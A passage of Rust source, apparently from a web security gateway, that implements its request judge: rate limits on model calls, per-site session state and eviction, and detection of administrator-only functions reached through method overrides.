//! The decision flow of docs/01 section 1.4, and the row that describes each
//! decision (docs/07 sections 7.4 and 7.5).

mod assessment;
pub use assessment::evidence_digest;
pub(crate) mod authorization;
mod business_ai;
pub mod files;
use crate::business;
pub use business_ai::DeferredAnalysis;
use business_ai::{CallScope, ReplyInfo};
use xshield_core::context::business::{BusinessInput, PageReport};
use xshield_core::context::trace::{SafetyVerdict, TraceBusinessAi};
pub(crate) mod flow;
pub(crate) mod styles;
use std::borrow::Cow;
use std::collections::{BTreeMap, BTreeSet, HashMap, HashSet};
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::{Arc, Mutex, MutexGuard, PoisonError, RwLock, TryLockError};
use std::time::{Duration, Instant};

use futures_util::{StreamExt, stream};
use sha2::{Digest, Sha256};
use xshield_core::context::ActionMode;
use xshield_core::context::learning::body_route_key;
use xshield_core::context::risk::address_group;
use xshield_core::context::trace::{TRACE_PATH_BYTES_MAX, TraceAction, TraceFunction};
use xshield_core::context::{
    Attempt, Conclusion, ContextKind, Continued, DecisionPath, DecisionRecord,
    FINGERPRINT_SLOTS_MAX, FINGERPRINTS_PER_SLOT_MAX, FieldCount, Fresh, IdentityRole, JevRecord,
    LoginUnbound, Mode, ObjectMap, ObservationSummary, Observed, OnJevUnavailable, Outcome,
    OverBudgetBodies, PublicAccess, Reliability, Resolved, SessionCredential, ShapeField, SiteSpec,
    Skip, Tier, Trace, TraceSession, TraceValue,
};
use xshield_core::kind::{Rules, Shown, Used, declares};
use xshield_core::model::{DIRECT_JEV_ENDPOINT, GATEWAY_JEV_ENDPOINT};
use xshield_core::path_template::is_templatable;

use crate::context::{
    CACHE_MINUTES, ContextKey, ContextStore, Digest16, EntryPass, HeldValue,
    LOGIN_CREDENTIAL_CHARS, Origin, Recent, SESSIONS_MAX, SessionContext, SessionIdentity, Source,
    label, request_number, request_text,
};
use crate::exposure;
use crate::jev::{JevFailure, JevPort, REPLY_BYTES_MAX, failure_code};
use crate::slots::{
    function_templates, identity_claims, origin_object, origin_tier, reliability_name,
    request_place, response_slot, route_template, tier_name,
};
use crate::state::typed;
use crate::state::{
    Answers, Batched, JudgeError, Prompt, StateFunction, StateInput, StateValue,
    build_states_with_business, conclude, parse_response, request_body,
};
use crate::subject;
use crate::tiers;
use crate::trace::{
    Place, cut, entry_trace, recent_trace, redacted_path, redacted_query, value_entry,
};
use crate::values::{
    ExtractedRequest, RequestValue, ResponseFacts, ResponseValue, extract_headers,
    extract_request_prefix, extract_response_facts, is_header_at, is_id_like, json_unescape,
    path_segment, percent_decode, value_kind,
};

/// Jev calls allowed per session per minute (docs/02 section 2.5).
pub const SESSION_CALLS_PER_MINUTE: u32 = 60;
/// Jev calls allowed per client address per minute for requests without a session.
pub const ADDRESS_CALLS_PER_MINUTE: u32 = 30;
/// All the sessions created from one source address together may make this many times the
/// per-session limit of Jev calls per minute (docs/02 section 2.5). A fixed value, not a setting.
const ADDRESS_SESSIONS_FACTOR: u32 = 10;
const WINDOW_MS: u64 = 60_000;
const LIMITER_MAX: usize = 50_000;
const RECENT_IN_STATE: usize = 10;
/// Field names listed in a response summary (docs/07 section 7.4.3).
const FIELDS_IN_SUMMARY: usize = 12;
/// Calls to Jev in flight at once for one request whose state is cut into batches (docs/02
/// section 2.5).
pub const JEV_PARALLEL_MAX: usize = 8;
/// Attempts at one Jev call while it times out: a timed out call is sent again once, and a second
/// timeout fails it (docs/02 section 2.5).
const JEV_TIMEOUT_ATTEMPTS: usize = 2;
/// The failure of a call that was not made because the site's content may not leave.
const EXTERNAL_REFUSED: &str = "JEV_EXTERNAL_REFUSED";
/// Most distinct tokens tracked for a truncated request's echo check. Beyond this, the response
/// to that request learns nothing rather than letting untracked tokens be echoed back.
const TOKENS_MAX: usize = 5_000;

/// Absolute lifetime of a visitor, in seconds. The edge uses the same cookie age.
pub const VISITOR_SECONDS: u64 = 24 * 60 * 60;

/// Fetch metadata observed by the edge. Neither metadata nor the visitor
/// handle grants a page, file, or business permission.
#[derive(Clone, Copy, Default, PartialEq, Eq)]
pub enum PageFetch {
    /// Requests outside the selected browser fetch shapes.
    #[default]
    Other,
    /// Foreground navigation to a document without additional inputs.
    Document,
    /// An exact same-origin style fetch with an explicit query string.
    Stylesheet,
}

/// A visitor has a separate namespace and never supplies a business session id.
#[derive(Clone, Copy)]
pub struct Visitor {
    id: Digest16,
    source: Option<u128>,
    authority: Option<Digest16>,
    eligible: bool,
    fetch: PageFetch,
    style_source: Option<u128>,
    minted: bool,
    shadow: bool,
}

impl Visitor {
    fn new(id: Digest16, source: Option<u128>, minted: bool) -> Self {
        Self {
            id,
            source,
            authority: None,
            eligible: false,
            fetch: PageFetch::Other,
            style_source: None,
            minted,
            shadow: false,
        }
    }

    /// Diagnostic-only handles cannot be used for ordinary visitor operations.
    #[must_use]
    pub fn live(self) -> bool {
        !self.shadow
    }

    /// Bind this request to the authority seen by the edge, including its port.
    #[must_use]
    pub fn with_origin(self, authority: &str, eligible: bool) -> Self {
        self.with_request_origin(authority, eligible, PageFetch::Other)
    }

    /// Bind the edge's exact authority and distinct request-shape checks.
    #[must_use]
    pub fn with_request_origin(
        mut self,
        authority: &str,
        eligible: bool,
        fetch: PageFetch,
    ) -> Self {
        self.fetch = fetch;
        let hash = Sha256::digest(authority.to_ascii_lowercase().as_bytes());
        self.authority = (!authority.is_empty())
            .then(|| hash.split_at(16).0.try_into().ok())
            .flatten();
        self.eligible = eligible;
        self
    }

    /// The only representation of a visitor kept in a trace.
    #[must_use]
    pub fn label(self) -> String {
        label(&self.id)
    }

    /// Whether the current request is for a dependency of this visitor's page.
    #[must_use]
    pub fn asset(self) -> bool {
        self.source.is_some()
    }
}

/// One request as the gateway sees it, before forwarding.
#[derive(Debug, Clone)]
pub struct RequestFacts<'a> {
    /// Gateway-assigned id, `req_` and 32 hex digits.
    pub request_id: &'a str,
    /// HTTP method.
    pub method: &'a str,
    /// Path without query.
    pub path: &'a str,
    /// Raw query string, if any.
    pub query: Option<&'a str>,
    /// `Content-Type` header.
    pub content_type: Option<&'a str>,
    /// Buffered request body.
    pub body: &'a [u8],
    /// The session credential value (cookie or header), if present.
    pub credential: Option<&'a str>,
    /// Client address text, used only to rate limit sessionless requests.
    pub client: &'a str,
    /// Unix time in milliseconds.
    pub now_ms: u64,
    /// The route resolution of the request: its logical path and interface name.
    /// `None` when no route covers it, which is a plain resolution of `path`.
    pub route: Option<&'a Resolved>,
    /// The request's header names, lower case, as the decision row keeps them.
    pub request_headers: &'a [String],
    /// The request's headers with their values, names in lower case, one entry per occurrence. Only
    /// a value with a special character becomes a request value (docs/01 section 1.3); the decision
    /// row still keeps only the names (`request_headers`).
    pub headers: &'a [(String, String)],
    /// The values of the method override headers the request carries (`X-HTTP-Method-Override`,
    /// `X-HTTP-Method`, `X-Method-Override`), one per occurrence, as sent (docs/07 section 7.9.18).
    /// Empty when the request has none.
    pub method_overrides: &'a [String],
    /// `body` is only the start of a request body larger than the edge reads: the rest was forwarded
    /// unread (docs/01 section 1.4). The request is then judged as truncated, whatever the body holds.
    pub body_over_limit: bool,
}

/// What to do with the request.
#[derive(Debug, Clone, PartialEq)]
pub struct Judgement {
    /// A frozen, redacted request for post-decision analysis, never for forwarding.
    pub analysis: Option<Box<DeferredAnalysis>>,
    /// Runtime session that was active on dispatch. Returned to observation
    /// only so a late response cannot recreate a retired session.
    pub bound: Option<Digest16>,
    /// Forward to the origin.
    pub forward: bool,
    /// Set for a file that a page of the origin loads.
    pub file: Option<files::FileRead>,
    /// Status to answer with when not forwarding: 401, 403, or 429 when the call budget is spent.
    pub refuse_status: u16,
    /// The row that describes the request (docs/07 section 7.4.1). Every
    /// request gets one, bypassed paths included. The gateway completes the
    /// edge fields and the status before the row is written.
    pub record: DecisionRecord,
    /// Digests of the values the request sent as references or routes (or tokens
    /// of the request when its values were not all extracted) that the session
    /// had not seen as references. Empty unless the request is forwarded. The
    /// edge hands them back in the [`Observation`] of this request's response
    /// only, which teaches the session nothing from an echo of them.
    pub sent: Vec<Digest16>,
    /// Digests of the values the request sent as `input` in a structured
    /// request (`!truncated`). Empty unless the request is forwarded. The edge
    /// hands them back in the [`Observation`] of this request's response only,
    /// where they are kept only when a JSON response places them in an id-like
    /// or declared identifier field.
    pub typed: Vec<Digest16>,
    /// Digests of the values the request sent that the site's tiers turn down: an attempt, or a
    /// sighting that proves no right (docs/01 section 1.4). Empty unless the request is forwarded.
    /// The edge hands them back in the [`Observation`] of this request's response only: that
    /// response teaches nothing from them, but a later response may show such a value as the
    /// object it is (a listing of the session's own objects).
    pub echo: Vec<Digest16>,
    /// Whether this request's response must teach nothing because a truncated
    /// request had more than [`TOKENS_MAX`] distinct tokens.
    pub skip_learning: bool,
    /// Whether the request carried a password field, or its values were not all read so it may
    /// have. The edge hands it back in the [`Observation`] of this request's response only: a
    /// credential that response issues starts a new session instead of continuing the old one
    /// (docs/01 section 1.2). Meaningful only when the request is forwarded.
    pub password: bool,
}

/// A response the origin returned, for [`Judge::observe`].
#[derive(Debug, Clone)]
pub struct Observation<'a> {
    /// Gateway-assigned id of the request this response answers.
    pub request_id: &'a str,
    /// The request's credential, if it had one.
    pub credential: Option<&'a str>,
    /// Client address; the context of requests that have no credential.
    pub client: &'a str,
    /// A credential the origin issued in this response (new `Set-Cookie`).
    pub issued_credential: Option<&'a str>,
    /// Response `Location`, for the page a redirect leads to.
    pub location: Option<&'a str>,
    /// HTTP method.
    pub method: &'a str,
    /// Path without query.
    pub path: &'a str,
    /// Origin status.
    pub status: u16,
    /// The request's route resolution; `None` when no route covers it.
    pub route: Option<&'a Resolved>,
    /// Response `Content-Type`.
    pub content_type: Option<&'a str>,
    /// Buffered response body (empty when it was not read).
    pub body: &'a [u8],
    /// Why the body was not read, when the gateway knows: compressed, too
    /// large, or a HEAD request.
    pub unread: Option<Skip>,
    /// The request was judged to be refused and was forwarded because the site
    /// is in observe mode. Its response teaches nothing (docs/07 section 7.4.6).
    pub would_block: bool,
    /// Unix time in milliseconds.
    pub now_ms: u64,
    /// The digests of the reference/route values or truncated tokens the request sent (see [`Judgement::sent`]).
    pub sent: &'a [Digest16],
    /// The digests of the input values the request sent (see [`Judgement::typed`]).
    pub typed: &'a [Digest16],
    /// The digests of the values the tiers turned down for this request (see [`Judgement::echo`]).
    pub echo: &'a [Digest16],
    /// Whether this response must teach nothing (see [`Judgement::skip_learning`]).
    pub skip_learning: bool,
    /// Whether the request carried a password field (see [`Judgement::password`]).
    pub password: bool,
    /// What the headers say about the body.
    pub delivery: Delivery,
}

/// What the origin sent.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Delivery {
    /// An answer that it wrote for this request.
    Answer,
    /// A stored file, which a user may have uploaded.
    File,
}

#[derive(Default)]
struct Limiter {
    windows: HashMap<Digest16, (u64, u32)>,
}

impl Limiter {
    /// Counts one call against the window of `key`, which allows `limit` calls a minute.
    #[cfg(test)]
    fn allow(&mut self, key: Digest16, limit: u32, now_ms: u64) -> bool {
        self.allow_all(&[(key, limit)], now_ms)
    }

    /// Counts one call against each of the windows `wanted` names (a key and its limit), but only
    /// when none of them is full: a refused call counts against none, and creates no window. A
    /// new key gets a window only while the map has room, so the map never passes its cap.
    fn allow_all(&mut self, wanted: &[(Digest16, u32)], now_ms: u64) -> bool {
        let new_keys = |windows: &HashMap<Digest16, (u64, u32)>| {
            wanted
                .iter()
                .filter(|(key, _)| !windows.contains_key(key))
                .count()
        };
        if self.windows.len() + new_keys(&self.windows) > LIMITER_MAX {
            self.windows
                .retain(|_, (start, _)| now_ms.saturating_sub(*start) < WINDOW_MS);
            // Every window is still running: a new key gets no call, so the map
            // stays at its cap and is not scanned again for each known key.
            if self.windows.len() + new_keys(&self.windows) > LIMITER_MAX {
                return false;
            }
        }
        let room = wanted.iter().all(|(key, limit)| {
            let used = match self.windows.get(key) {
                Some((start, used)) if now_ms.saturating_sub(*start) < WINDOW_MS => *used,
                _ => 0,
            };
            used < *limit
        });
        if !room {
            return false;
        }
        for (key, _) in wanted {
            let entry = self.windows.entry(*key).or_insert((now_ms, 0));
            if now_ms.saturating_sub(entry.0) >= WINDOW_MS {
                *entry = (now_ms, 0);
            }
            entry.1 += 1;
        }
        true
    }
}

#[derive(Default)]
struct SiteState {
    store: ContextStore,
    /// The last structure reported per route: route digest to structure digest.
    shapes: HashMap<Digest16, Digest16>,
    files: files::Files,
    business: business::Shared,
}

struct SiteEntry {
    state: Mutex<SiteState>,
}

impl SiteEntry {
    fn new() -> Self {
        Self {
            state: Mutex::new(SiteState::default()),
        }
    }

    fn lock(&self) -> MutexGuard<'_, SiteState> {
        self.state.lock().unwrap_or_else(PoisonError::into_inner)
    }

    fn try_lock(&self) -> Option<MutexGuard<'_, SiteState>> {
        match self.state.try_lock() {
            Ok(guard) => Some(guard),
            Err(TryLockError::Poisoned(err)) => Some(err.into_inner()),
            Err(TryLockError::WouldBlock) => None,
        }
    }
}

/// Routes whose structure is remembered; the memory starts again when full.
const SHAPES_MAX: usize = 4_096;
/// Upper bound on global eviction steps per request so a heavily contended table never spins.
const EVICT_STEPS_MAX: usize = 16;

/// The judge: one per gateway process.
///
/// Mutable context and route shapes are partitioned per site so concurrent
/// requests for different sites never block on each other's locks. Only the
/// cross-site rate-limit windows share a tiny lock taken briefly in [`Judge::admit`].
pub struct Judge<J: JevPort> {
    key: ContextKey,
    jev: J,
    prompt: Prompt,
    business_prompt: Prompt,
    sites: RwLock<HashMap<String, Arc<SiteEntry>>>,
    limiter: Mutex<Limiter>,
    origin_counts: Mutex<HashMap<Digest16, usize>>,
    total_sessions: AtomicUsize,
}

enum Plan {
    Done(Verdict),
    Ask {
        session_id: Option<Digest16>,
        limit_keys: Vec<Digest16>,
        values: Vec<StateValue>,
    },
}

/// What settling a request's values came to: the values the state lists, the
/// values the trace lists, whether every value was verified, whether one of
/// them is an attempt, and whether the request's path cannot be templated on a
/// site that judges public access (such a request is never fast-allowed).
struct PlannedValues {
    values: Vec<StateValue>,
    shown: Vec<TraceValue>,
    all_known: bool,
    attempted: bool,
    unplaceable: bool,
}

#[derive(Clone, Copy)]
enum Verdict {
    Safe(DecisionPath),
    Unsafe(DecisionPath),
    Unjudged(DecisionPath),
    /// The session's or address's Jev calls for this minute are used up. No call is made, and the
    /// request is refused with 429 whatever `on_jev_unavailable` says (docs/02 section 2.5).
    CallLimited,
    /// Jev judged the part of the body it was sent safe. The body does not fit the batch budget on
    /// a route learned as usually small, and `over_budget_bodies` is `observe`: the request is
    /// forwarded and logged as `would_block`, in enforce mode too (docs/02 section 2.4).
    WouldRefuse,
}

/// The session context a Jev state and its trace are built from, copied out of
/// the lock.
struct Snapshot {
    age: u64,
    entries: Vec<EntryPass>,
    recent: Vec<Recent>,
    /// `admin`, `ordinary`, or `undeclared` while the origin has shown no role.
    role: &'static str,
}

impl Default for Snapshot {
    fn default() -> Self {
        Self {
            age: 0,
            entries: Vec::new(),
            recent: Vec::new(),
            role: "undeclared",
        }
    }
}

/// The judging parameters in effect for one request: the code defaults, each
/// replaced by the site's `advanced` section where the site sets it
/// (docs/07 section 7.6.3).
struct Tuning<'a> {
    jev_timeout: Duration,
    session_calls: u32,
    address_calls: u32,
    /// Allow reuse window in milliseconds; 0 turns the cache off.
    cache_ms: u64,
    /// The site's kind rules: synonym pairs and declared field kinds.
    rules: Rules,
    secret_words: &'a [String],
    /// The site's object map: the kind of object each confirmed position carries.
    objects: &'a ObjectMap,
}

impl<'a> Tuning<'a> {
    fn new(site: &'a SiteSpec, jev_default: Duration) -> Self {
        let advanced = site.advanced();
        let default_ms = u32::try_from(jev_default.as_millis()).unwrap_or(u32::MAX);
        Self {
            jev_timeout: Duration::from_millis(u64::from(advanced.jev_timeout_ms_or(default_ms))),
            session_calls: advanced.session_calls_per_minute_or(SESSION_CALLS_PER_MINUTE),
            address_calls: advanced.address_calls_per_minute_or(ADDRESS_CALLS_PER_MINUTE),
            cache_ms: if site.business_ai().is_some() {
                0
            } else {
                u64::from(advanced.allow_cache_minutes_or(CACHE_MINUTES)) * 60_000
            },
            rules: Rules::of(advanced),
            secret_words: advanced.secret_fields(),
            objects: site.objects(),
        }
    }
}

/// Request-side precomputation for one extracted value so [`Judge::plan_values`] performs no
/// HMACs or route placement inside the site lock.
struct PreparedValue<'a> {
    digest: Digest16,
    slot: String,
    request_object: Option<&'a str>,
    access: Option<PublicAccess>,
    unplaced: bool,
}

impl PreparedValue<'_> {
    fn verified(
        &self,
        policy: Option<&xshield_core::context::authorization::Rule>,
        value: &RequestValue,
        judged: tiers::Judged,
    ) -> bool {
        !value.inert
            && !self.unplaced
            && !is_header_at(&value.at)
            && (judged.verified
                || (judged.attempt.is_none()
                    && self.access.is_none()
                    && authorization::verified(policy, &value.at, &value.value)))
    }
}

/// One request as the judge works on it: the facts, the entry it matched, the
/// session it names and the parameters of its site.
struct Turn<'a> {
    inspection: Option<SafetyVerdict>,
    site: &'a SiteEntry,
    spec: &'a SiteSpec,
    started: Instant,
    request: &'a RequestFacts<'a>,
    /// The request's logical path and interface name.
    resolved: &'a Resolved,
    entry: bool,
    /// The credential's session, when the store holds a live one (docs/01 section 1.2). A credential no
    /// session holds is judged as no credential at all.
    session_id: Option<Digest16>,
    /// Visitor evidence for this exact request, independent of the business credential.
    visitor: Option<Visitor>,
    /// A file that a page named, for this exact request.
    file: Option<files::Named>,
    style: bool,
    /// Anonymous context of this visitor, falling back to the client address.
    address: Digest16,
    /// The source address group of the request, which a session it creates is recorded under
    /// (see [`address_group`]).
    origin: Digest16,
    /// Why the held login that should have started the credential's session did not (docs/07 section
    /// 7.4.3). Set for a credential that no session holds; the trace of an entry keeps it.
    unbound: Option<LoginUnbound>,
    /// Set when this request is the first to arrive under a credential the origin reissued to the
    /// session; the trace of the request keeps it.
    continued: Option<Continued>,
    extracted: &'a ExtractedRequest,
    prepared_values: &'a [PreparedValue<'a>],
    business: Option<&'a BusinessInput>,
    local: Option<&'a business::local::Frame>,
    unplaceable: bool,
    cache_key: &'a Digest16,
    tuning: &'a Tuning<'a>,
    /// The session credential as it must be redacted (see [`redaction_secret`]).
    secret: Option<&'a str>,
    /// What the site's function table says about the request, when the table guards functions.
    function: Option<FunctionView>,
}

impl Turn<'_> {
    // Only the configured visitor path can reach Jev with neither a session nor an entry.
    fn visitor_operation(&self) -> bool {
        self.session_id.is_none() && !self.entry
    }

    fn public_asset(&self) -> bool {
        // Only an exact dependency of this visitor can pass outside entries.
        // Requests with additional input or business policy stay protected.
        (self.visitor.is_some_and(Visitor::asset) || self.file.is_some())
            && !self.entry
            && self.unconstrained_file()
    }

    fn unconstrained_file(&self) -> bool {
        self.function
            .as_ref()
            .is_none_or(|f| !f.attempt && !f.unknown)
            && !self.extracted.truncated
            && self
                .extracted
                .values
                .iter()
                .all(|value| !is_header_at(&value.at))
            && self
                .prepared_values
                .iter()
                .all(|p| p.request_object.is_none() && p.access.is_none())
    }

    fn current_ms(&self) -> u64 {
        self.request
            .now_ms
            .saturating_add(u64::from(elapsed_millis(self.started)))
    }

    fn check_source(
        &self,
        state: &mut SiteState,
        action: &TraceAction,
    ) -> Result<(), &'static str> {
        state.check_visitor_source(
            self.visitor,
            action,
            self.current_ms(),
            self.request.request_id,
            false,
        )
    }
}

impl SiteState {
    fn check_visitor_source(
        &mut self,
        visitor: Option<Visitor>,
        action: &TraceAction,
        now: u64,
        request: &str,
        commit: bool,
    ) -> Result<(), &'static str> {
        let visitor = visitor.ok_or("visitor_missing")?;
        let authority = visitor.authority.ok_or("page_missing")?;
        let source = action.page_source.as_deref().ok_or("page_missing")?;
        let ctx = self
            .store
            .existing(visitor.id, now)
            .filter(|c| c.age_seconds(now) < VISITOR_SECONDS)
            .ok_or("visitor_missing")?;
        match ctx.pages.recheck(authority, now, source) {
            "action_matched" if ctx.flows.shadow => Err("visitor_missing"),
            "action_matched" if !ctx.flows.check(action, request, now, commit) => {
                Err("flow_missing")
            }
            "action_matched" => Ok(()),
            other => Err(other),
        }
    }
}

/// What the site's function table says about one request (docs/07 section 7.9.18). Worked out once in
/// [`Judge::judge`] for a site whose map guards functions; `plan`, `ask_jev` and `remember_allow` read it.
#[derive(Debug, Clone, PartialEq, Eq)]
struct FunctionView {
    /// The function the request is looked up as: the upper-case transport method, one space, and the
    /// route template of the redacted path. The trace keeps it, so no credential reaches it.
    key: String,
    /// The key of the administrator-only function of the table the request reaches, when it reaches one.
    admin_entry: Option<String>,
    /// The request reaches an administrator-only function and the session is not an administrator's.
    attempt: bool,
    /// The site asks about unknown functions and the table does not list the request's function.
    unknown: bool,
}

impl FunctionView {
    /// The `function` of the state: present only for an attempt or an unknown function.
    fn state(&self) -> Option<StateFunction> {
        (self.attempt || self.unknown).then_some(StateFunction {
            admin_attempt: self.attempt,
            unknown: self.unknown,
        })
    }

    /// The `function` of the trace: present when the request reaches an administrator-only function, or
    /// when its function is unknown (docs/07 section 7.4.3).
    fn trace(&self) -> Option<TraceFunction> {
        (self.admin_entry.is_some() || self.unknown).then(|| TraceFunction {
            key: self.key.clone(),
            entry: self.admin_entry.clone(),
            tier: self.admin_entry.as_ref().map(|_| "admin".to_owned()),
            attempt: self.attempt.then_some(Attempt::OverPrivilege),
            known: self.unknown.then_some(false),
        })
    }
}

/// The key of the first administrator-only function that one of `templates` reaches under one of
/// `methods`, the methods taken in order (docs/07 section 7.9.18). `None` when no method reaches one.
fn first_admin_function<'m>(
    objects: &ObjectMap,
    templates: &[String],
    methods: impl Iterator<Item = &'m str>,
) -> Option<String> {
    for method in methods {
        for template in templates {
            if objects.admin_only(method, template) {
                return objects
                    .function_of(method, template)
                    .map(|function| function.key.clone());
            }
        }
    }
    None
}

/// The function view of one request, or `None` when the site's table does not guard functions. A site
/// without a guarding table is judged exactly as before, and runs no lookup for it (docs/07 section 7.9.18).
fn function_view(
    objects: &ObjectMap,
    request: &RequestFacts<'_>,
    extracted: &ExtractedRequest,
    logical: &str,
    secret: Option<&str>,
    admin: bool,
) -> Option<FunctionView> {
    if !objects.guards_functions() {
        return None;
    }
    let method = request.method.to_ascii_uppercase();
    let templates = function_templates(logical);
    let first = templates.first().map_or("", String::as_str);
    // The administrator-only function the request reaches: the transport method first, then each method
    // the request names for itself, each with every template, in that order. The first hit names it.
    let overrides = override_methods(&method, request, extracted);
    let candidates = std::iter::once(method.as_str()).chain(overrides.iter().map(String::as_str));
    let mut admin_entry = first_admin_function(objects, &templates, candidates);
    // A body read as one text may hold a `_method` this reader did not read, naming any method the table
    // holds. Each of those methods is tried, in the table's order, the ones already tried left out
    // (docs/07 section 7.9.18). The request is then judged by the stricter method.
    if admin_entry.is_none() && extracted.method_field_unread {
        let tried: Vec<&str> = std::iter::once(method.as_str())
            .chain(overrides.iter().map(String::as_str))
            .collect();
        let mut untried: Vec<&str> = Vec::new();
        for table_method in objects
            .functions()
            .iter()
            .filter_map(|function| function.key.split(' ').next())
        {
            if !tried.contains(&table_method) && !untried.contains(&table_method) {
                untried.push(table_method);
            }
        }
        admin_entry = first_admin_function(objects, &templates, untried.into_iter());
    }
    let attempt = admin_entry.is_some() && !admin;
    // Unknown is judged on the transport method and the first template only: the table was learned from
    // the traffic's methods and paths, not from the overrides or the decoded slashes. An administrator's
    // session is not asked about an unknown function: the table does not list every administrator
    // interface, so such a request is judged by its values alone (docs/07 section 7.9.18).
    let unknown = !admin
        && objects.asks_unknown_functions()
        && (!is_templatable(logical) || !objects.knows_function(&method, first));
    let redacted = redacted_path(logical, secret);
    let key = cut(
        format!("{method} {}", route_template(&redacted)),
        TRACE_PATH_BYTES_MAX,
    );
    Some(FunctionView {
        key,
        admin_entry,
        attempt,
        unknown,
    })
}

/// The methods a request names for itself other than its transport method (docs/07 section 7.9.18): the
/// values of its method override headers and of its `_method` field in the query or the body. Each value is
/// trimmed and upper-cased; one that is 3 to 7 ASCII letters counts, once, and the transport method is left out.
fn override_methods(
    method: &str,
    request: &RequestFacts<'_>,
    extracted: &ExtractedRequest,
) -> Vec<String> {
    let fields = extracted
        .values
        .iter()
        .filter(|value| value.at == "query._method" || value.at == "body._method")
        .map(|value| value.value.as_str());
    let mut methods: Vec<String> = Vec::new();
    for raw in request
        .method_overrides
        .iter()
        .map(String::as_str)
        .chain(fields)
    {
        let named = raw.trim().to_ascii_uppercase();
        let letters =
            (3..=7).contains(&named.len()) && named.bytes().all(|byte| byte.is_ascii_uppercase());
        if letters && named != method && !methods.contains(&named) {
            methods.push(named);
        }
    }
    methods
}

impl<J: JevPort> Judge<J> {
    /// Only the explicit IPv4 loopback context adapter accepts option text.
    #[must_use]
    pub fn local_context(&self) -> bool {
        business::local::generation(&self.jev).is_some()
    }

    /// The label of the session a credential belongs to on `site`, for a row of a request that
    /// is not judged. Empty when no live session holds it; nothing is marked active.
    #[must_use]
    pub fn session_label(&self, site: &SiteSpec, credential: Option<&str>, now_ms: u64) -> String {
        let Some(credential) = credential else {
            return String::new();
        };
        let id = self.session_key(site.policy_scope(), credential);
        let entry = self.site(site.name());
        let owner = entry.lock().store.owner_of(&id, now_ms);
        owner.map(|id| label(&id)).unwrap_or_default()
    }

    /// A site's own name for the response header that marks what the gateway opens, and for
    /// the page script's path: the same on every instance and after a restart, and nothing in
    /// it names the product.
    #[must_use]
    pub fn site_tag(&self, site: &str) -> String {
        let mut tag = label(&self.key.mac("xshield/takeover-tag/v1", site.as_bytes()));
        tag.truncate(12);
        tag
    }

    /// The additional request inspector is specific to the checked model.
    /// The route and revision are checked again for the actual model call.
    #[must_use]
    pub fn request_inspection_enabled(&self) -> bool {
        self.jev.model() == assessment::MODEL
    }

    /// A judge with empty context.
    #[must_use]
    pub fn new(key: ContextKey, jev: J) -> Self {
        Self {
            key,
            jev,
            prompt: Prompt::new(),
            business_prompt: Prompt::business_ai(),
            sites: RwLock::new(HashMap::new()),
            limiter: Mutex::new(Limiter::default()),
            origin_counts: Mutex::new(HashMap::new()),
            total_sessions: AtomicUsize::new(0),
        }
    }

    /// The Jev port this judge calls, for the configuration the gateway reports.
    #[must_use]
    pub fn jev(&self) -> &J {
        &self.jev
    }

    /// The fixed questions this judge asks, with their version id.
    #[must_use]
    pub fn prompt(&self) -> &Prompt {
        &self.prompt
    }

    /// The instruction version used by sites with per-request analysis.
    #[must_use]
    pub fn business_prompt(&self) -> &Prompt {
        &self.business_prompt
    }

    fn site(&self, name: &str) -> Arc<SiteEntry> {
        {
            let sites = self.sites.read().unwrap_or_else(PoisonError::into_inner);
            if let Some(entry) = sites.get(name) {
                return Arc::clone(entry);
            }
        }
        let mut sites = self.sites.write().unwrap_or_else(PoisonError::into_inner);
        Arc::clone(
            sites
                .entry(name.to_owned())
                .or_insert_with(|| Arc::new(SiteEntry::new())),
        )
    }

    fn site_snapshot(&self) -> Vec<Arc<SiteEntry>> {
        self.sites
            .read()
            .unwrap_or_else(PoisonError::into_inner)
            .values()
            .map(Arc::clone)
            .collect()
    }

    fn sync_store(&self, before: usize, store: &mut ContextStore) {
        let after = store.len();
        if after > before {
            self.total_sessions
                .fetch_add(after - before, Ordering::AcqRel);
        } else if before > after {
            self.total_sessions
                .fetch_sub(before - after, Ordering::AcqRel);
        }
        if !store.has_origin_deltas() {
            return;
        }
        let deltas = store.take_origin_deltas();
        let mut origins = self
            .origin_counts
            .lock()
            .unwrap_or_else(PoisonError::into_inner);
        for (origin, delta) in deltas {
            if delta > 0 {
                *origins.entry(origin).or_insert(0) += delta.unsigned_abs();
            } else if delta < 0 {
                let drop = delta.unsigned_abs();
                if let Some(count) = origins.get_mut(&origin) {
                    *count = count.saturating_sub(drop);
                    if *count == 0 {
                        origins.remove(&origin);
                    }
                }
            }
        }
    }

    fn with_site<R>(&self, entry: &SiteEntry, f: impl FnOnce(&mut SiteState) -> R) -> R {
        let mut guard = entry.lock();
        let before = guard.store.len();
        let out = f(&mut guard);
        self.sync_store(before, &mut guard.store);
        out
    }

    /// Ensures room in the global [`SESSIONS_MAX`] budget for `needed` new sessions before mutating
    /// `entry`. Must be called with `guard` held; may temporarily drop and re-acquire `guard` so two
    /// site locks are never held simultaneously and global eviction never waits on a busy site.
    fn ensure_room_for<'a>(
        &self,
        entry: &'a SiteEntry,
        mut guard: MutexGuard<'a, SiteState>,
        needed: usize,
        now_ms: u64,
    ) -> MutexGuard<'a, SiteState> {
        if needed == 0 || self.total_sessions.load(Ordering::Acquire) + needed <= SESSIONS_MAX {
            return guard;
        }
        let before = guard.store.len();
        guard.store.prune_expired(now_ms);
        self.sync_store(before, &mut guard.store);
        if self.total_sessions.load(Ordering::Acquire) + needed <= SESSIONS_MAX {
            return guard;
        }
        let snapshot = self.site_snapshot();
        if snapshot.len() <= 1 {
            for _ in 0..needed {
                if self.total_sessions.load(Ordering::Acquire) + needed <= SESSIONS_MAX {
                    break;
                }
                let before = guard.store.len();
                guard.store.make_room(now_ms);
                let after = guard.store.len();
                self.sync_store(before, &mut guard.store);
                if after == before {
                    break;
                }
            }
            return guard;
        }
        drop(guard);
        self.evict_globally(&snapshot, needed, now_ms);
        entry.lock()
    }

    /// Evicts up to `needed` sessions across unlocked sites to keep total sessions within
    /// [`SESSIONS_MAX`]. Uses `try_lock` exclusively so a busy site never stalls another site, and
    /// consults the complete process-wide `origin_counts` table so a locked site with a large origin
    /// never causes smaller-origin sessions on unlocked sites to be evicted instead.
    fn evict_globally(&self, sites: &[Arc<SiteEntry>], needed: usize, now_ms: u64) {
        for site in sites {
            let Some(mut guard) = site.try_lock() else {
                continue;
            };
            let before = guard.store.len();
            guard.store.prune_expired(now_ms);
            self.sync_store(before, &mut guard.store);
        }
        for _ in 0..EVICT_STEPS_MAX {
            if self.total_sessions.load(Ordering::Acquire) + needed <= SESSIONS_MAX {
                return;
            }
            let (most, tied) = {
